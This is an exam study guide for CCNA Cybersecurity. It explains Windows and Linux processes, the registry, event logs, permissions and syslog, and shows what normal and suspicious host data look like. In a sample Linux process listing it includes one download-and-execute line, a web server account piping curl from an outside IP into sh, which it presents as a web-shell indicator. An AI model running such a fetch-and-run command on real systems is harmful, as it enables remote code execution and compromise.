A SOC analyst reads host data all day: a process list, a registry key, an event log entry, a file listing with permissions. To tell normal from suspicious, you must know what each operating system component is for and what it normally looks like. CCNA Cybersecurity items describe a scenario (a process tree, a log line, a path, a command output) and ask which Windows or Linux component it involves, or which detail in it is abnormal.

<!-- section: os-architecture | objectives: 3.2.1 -->
## Kernel, user mode, processes and threads

Both Windows and Linux split execution into two privilege levels:

| Component | Role | Security meaning |
| --- | --- | --- |
| Kernel (kernel mode) | Manages memory, processes, devices and the file system; drivers run here | Code in the kernel controls everything; a kernel rootkit can hide processes and files from every user-mode tool |
| User mode | Applications and most services run here, isolated from each other and from the kernel | A crash or compromise stays inside the process, unless the attacker escalates privileges |
| Process | A running instance of a program, with its own virtual address space, a process ID (PID) and a parent (PPID) | The parent-child relationship is the first thing to check in an alert |
| Thread | The unit of execution inside a process; a process has one or more threads | Code injection runs a malicious thread inside a legitimate process |
| Virtual memory | Each process sees its own address space, mapped by the OS to RAM or to the page file or swap | Process memory holds decrypted data, keys and injected code, which is why memory is collected first |
| Stack and heap | Per-thread stack for function calls and local variables; heap for dynamic allocations | The targets of stack-based and heap-based overflows |

On Windows, a program loads shared code from **dynamic-link libraries** (DLLs); on Linux, from shared objects (`.so`). A process accesses objects (files, registry keys, other processes) through **handles** that the kernel checks against the object's permissions. Every process runs with the identity and privileges of an account: on Windows an **access token** carrying the user's security identifier (SID), on Linux a user ID (UID), where **UID 0 is root**.

> **Exam trap.** A process is not a program file: the same `svchost.exe` file runs as many processes. And a malicious thread injected into a legitimate process shows the legitimate process name in a task list; the clue is the behaviour (unexpected network connections, unusual memory), not the name.

<!-- section: windows-processes | objectives: 3.2.1 -->
## Windows processes and services

Windows starts a predictable chain of system processes. Knowing the normal tree makes impostors visible:

| Process | Normal parent | Normal path and count |
| --- | --- | --- |
| `smss.exe` (Session Manager) | System | `C:\Windows\System32`, one master instance |
| `wininit.exe` | an `smss.exe` instance that exits | `C:\Windows\System32`, one |
| `services.exe` (Service Control Manager) | `wininit.exe` | `C:\Windows\System32`, one |
| `lsass.exe` (Local Security Authority) | `wininit.exe` | `C:\Windows\System32`, one; holds credentials in memory |
| `svchost.exe` (service host) | `services.exe` | `C:\Windows\System32`, many instances, each started with `-k` and a service group |
| `explorer.exe` (user shell) | `userinit.exe`, which exits | `C:\Windows`, one per logged-on user |

A **service** is a program that the Service Control Manager starts, usually at boot and without a logged-on user, under an account such as LocalSystem, LocalService or NetworkService. Services are both a target (a vulnerable service running as LocalSystem gives full control) and a persistence method (an attacker installs a new service).

Suspicious signs in a process list: a system name in the wrong folder (`C:\Users\Public\svchost.exe`), a misspelled name (`scvhost.exe`, `lsas.exe`), a second `lsass.exe`, an `svchost.exe` whose parent is not `services.exe`, or an Office application or browser that spawns `cmd.exe` or `powershell.exe`.

```powershell
tasklist /svc
netstat -ano
Get-CimInstance Win32_Process | Select-Object ProcessId, ParentProcessId, Name, CommandLine
```

`tasklist /svc` lists the services hosted in each process, `netstat -ano` maps each connection to the owning PID, and the `Win32_Process` class adds the parent PID and the full command line.

<!-- section: windows-registry-filesystem | objectives: 3.2.1 -->
## The Windows registry and file system

The **registry** is the hierarchical database where Windows stores system, hardware, application and user configuration. It is organized in predefined root keys:

| Root key | Contents |
| --- | --- |
| `HKEY_LOCAL_MACHINE` (HKLM) | Computer-wide configuration, for every user (subkeys SAM, SECURITY, SOFTWARE, SYSTEM) |
| `HKEY_CURRENT_USER` (HKCU) | Configuration of the logged-on user; a subkey of HKU |
| `HKEY_USERS` (HKU) | All loaded user profiles |
| `HKEY_CLASSES_ROOT` (HKCR) | File associations and COM registration, a merged view of the HKLM and HKCU `Software\Classes` keys |
| `HKEY_CURRENT_CONFIG` | The hardware profile used at startup |

Keys contain subkeys and values; values have a type such as `REG_SZ` (string), `REG_EXPAND_SZ` (string with variables), `REG_MULTI_SZ`, `REG_DWORD` (32-bit number), `REG_QWORD` and `REG_BINARY`. The HKLM hives are stored as files in `%SystemRoot%\System32\Config`; each user's HKCU is the `NTUSER.DAT` file of the profile.

The registry matters to analysts mainly for **persistence**: a value under a Run key starts a program at every logon.

```text
HKCU\Software\Microsoft\Windows\CurrentVersion\Run
    Updater    REG_SZ    C:\Users\jdoe\AppData\Roaming\upd\updater.exe -silent
```

A Run value pointing to an executable in a user-writable folder (`AppData`, `Temp`, `Users\Public`) is a classic finding. Other persistence locations: `RunOnce` keys, services (`HKLM\SYSTEM\CurrentControlSet\Services`), scheduled tasks and startup folders.

The Windows file system is **NTFS**: it records owner, access control lists (ACLs) and timestamps for each file, and supports **alternate data streams**, extra named streams attached to a file that a normal directory listing does not show, a known hiding place. Paths that matter: `C:\Windows\System32` (system binaries), `C:\Program Files` (installed applications), `C:\Users\<user>` profiles with `AppData` and `Temp` (per-user, writable without administrator rights).

> **Exam trap.** HKCU affects one user, who can change it without administrator rights; HKLM affects the whole computer. A Run value under HKLM starts at the logon of every user, one under HKCU only at that user's logon, so read the hive before judging the scope of a persistence entry. Machine-wide changes are normally an administrator's task: an HKLM entry from an unknown program raises the question of how it obtained the rights to write there.

<!-- section: windows-event-logs | objectives: 3.2.1 -->
## Windows event logs

Windows records events in logs viewed with Event Viewer (`.evtx` files in `C:\Windows\System32\winevt\Logs`). The three classic logs are **Application** (events written by applications), **System** (drivers, services, OS components) and **Security** (audit events: logons, privilege use, object access, process creation, policy changes, written by the Local Security Authority). Many components add their own logs under Applications and Services Logs, for example PowerShell Operational.

| Event ID | Log | Meaning |
| --- | --- | --- |
| 4624 | Security | An account was successfully logged on |
| 4625 | Security | An account failed to log on |
| 4672 | Security | Special privileges assigned to a new logon (an administrative logon) |
| 4688 | Security | A new process has been created (with command line if enabled) |
| 4720 | Security | A user account was created |
| 4732 | Security | A member was added to a security-enabled local group |
| 1102 | Security | The audit log was cleared |
| 4697 | Security | A service was installed in the system |

The **logon type** field of 4624 and 4625 tells how the account logged on:

| Logon type | Name | Typical cause |
| --- | --- | --- |
| 2 | Interactive | Keyboard logon at the console |
| 3 | Network | Access to a share or another network service |
| 4 | Batch | Scheduled task |
| 5 | Service | A service started by the Service Control Manager |
| 7 | Unlock | Workstation unlocked |
| 10 | RemoteInteractive | Remote Desktop |
| 11 | CachedInteractive | Logon with cached domain credentials, no domain controller contacted |

> **Exam tip.** Many 4625 events followed by a 4624 for the same account from the same source address is a successful password guess. Logon type 10 from an internet address means RDP exposed to the internet. A 1102 event on a server is itself an indicator: attackers clear logs to cover their tracks.

<!-- section: linux-components | objectives: 3.2.1 -->
## Linux kernel, shell, init and processes

| Component | Role |
| --- | --- |
| Kernel | Hardware, memory, processes, file systems, network stack; extended by loadable kernel modules |
| Shell (`bash`, `sh`, `zsh`) | Command interpreter; reads commands and starts processes |
| init (systemd on most current distributions) | First user-space process, **PID 1**; starts and supervises services |
| Daemon | A background service process (`sshd`, `crond`, `httpd`), usually started by systemd |
| `/proc` | Virtual file system exposing kernel and per-process information (`/proc/<pid>/cmdline`, `/proc/<pid>/exe`) |

A new process is created when a parent duplicates itself (**fork**) and the child loads a new program (**exec**). Every process has a PID and a PPID; a process whose parent ends is adopted by init.

```bash
$ ps -ef
UID        PID  PPID  C STIME TTY          TIME CMD
root         1     0  0 08:01 ?        00:00:02 /usr/lib/systemd/systemd
root       812     1  0 08:01 ?        00:00:00 sshd: /usr/sbin/sshd -D
www-data  2210  2195  0 09:14 ?        00:00:00 /usr/sbin/apache2 -k start
www-data  4471  2210  0 10:02 ?        00:00:00 /bin/sh -c curl -s http://203.0.113.9/x | sh
```

The last line is the finding: the web server account spawned a shell that downloads and runs a script, the signature of a web shell or a command injection.

Scheduled execution uses **cron** (`/etc/crontab`, `/etc/cron.d/`, per-user crontabs edited with `crontab -e`) and systemd timers; both are persistence locations, like new systemd unit files and additions to shell start-up files (`~/.bashrc`).

<!-- section: linux-files-permissions | objectives: 3.2.1 -->
## Linux file system, accounts and permissions

Everything in Linux is a file under one tree rooted at `/`:

| Path | Contents |
| --- | --- |
| `/bin`, `/sbin`, `/usr/bin` | Commands and system binaries |
| `/etc` | System configuration (`/etc/passwd`, `/etc/shadow`, `/etc/ssh/sshd_config`) |
| `/home` | Users' home directories; `/root` for root |
| `/var/log` | Log files |
| `/tmp` | Temporary files, writable by every user |
| `/dev`, `/proc` | Devices and process information |

`/etc/passwd` lists accounts, one per line, `name:x:UID:GID:comment:home:shell`, and is readable by everyone; the password hashes are in **`/etc/shadow`**, readable only by root. A second account with UID 0 in `/etc/passwd` is a backdoor with root rights.

Permissions are read, write and execute (`r`, `w`, `x`, worth 4, 2, 1) for the **owner**, the **group** and **others**:

```bash
$ ls -l /usr/bin/passwd /tmp/.cache/kworker
-rwsr-xr-x 1 root root   68208 Mar 14  2025 /usr/bin/passwd
-rwxrwxrwx 1 www-data www-data 912384 Dec  8 10:03 /tmp/.cache/kworker
```

`rwsr-xr-x` is mode 4755: the `s` is the **setuid** bit, so the program runs with its owner's (root's) privileges, normal for `passwd`, suspicious on an unknown binary. The second file is a hidden directory in `/tmp`, owned by the web server account, mode 777 and named like a kernel thread: three indicators at once.

> **Exam trap.** `chmod 755` means owner `rwx`, group `r-x`, others `r-x`; 777 gives everyone write access. A file name in brackets or named `kworker` in a process list does not make it a kernel thread: real kernel threads have no executable file on disk.

<!-- section: linux-logs | objectives: 3.2.1 -->
## Linux logs and syslog severities

Linux logs are written by the syslog daemon (`rsyslog`) into `/var/log` and by the systemd journal, read with `journalctl` (`journalctl -u sshd` for one service).

| File | Contents |
| --- | --- |
| `/var/log/auth.log` (Debian, Ubuntu) or `/var/log/secure` (Red Hat family) | Authentication: SSH logons, `sudo`, `su` |
| `/var/log/syslog` (Debian, Ubuntu) or `/var/log/messages` (Red Hat family) | General system messages |
| `/var/log/kern.log` | Kernel messages |
| `/var/log/apache2/`, `/var/log/httpd/` | Web server access and error logs |

Syslog messages carry a facility (the source, such as `auth` or `kern`) and a **severity** from 0 to 7 (RFC 5424): 0 Emergency, 1 Alert, 2 Critical, 3 Error, 4 Warning, 5 Notice, 6 Informational, 7 Debug. The lower the number, the more severe the event.

> **Exam tip.** Windows: event logs, registry, services, `lsass.exe`. Linux: `/var/log` text files, `/etc/passwd` and `/etc/shadow`, systemd and cron. When a scenario gives a component, first identify the operating system, then the component's normal behaviour, then the deviation.

<!-- section: key-points -->
## Key points

- Kernel mode controls everything; user-mode processes have a PID, a parent, threads, virtual memory and an account's privileges (SID on Windows, UID on Linux, root is UID 0).
- Normal Windows tree: `wininit.exe` starts `services.exe` and `lsass.exe`; `services.exe` starts `svchost.exe`. Wrong parent, wrong path, misspelled name or duplicate `lsass.exe` = suspicious.
- Registry: HKLM machine-wide, HKCU per user; Run keys, services and scheduled tasks are persistence locations. NTFS alternate data streams hide data.
- Event IDs: 4624/4625 logons (type 3 network, 10 RDP), 4688 process creation, 4720 account created, 1102 log cleared, 4697 service installed.
- Linux: systemd is PID 1, daemons run services, cron schedules tasks; `/etc/shadow` holds hashes; setuid and 777 permissions deserve a look.
- Linux logs: `auth.log` or `secure` for authentication; syslog severity 0 (Emergency) is the most severe, 7 (Debug) the least.
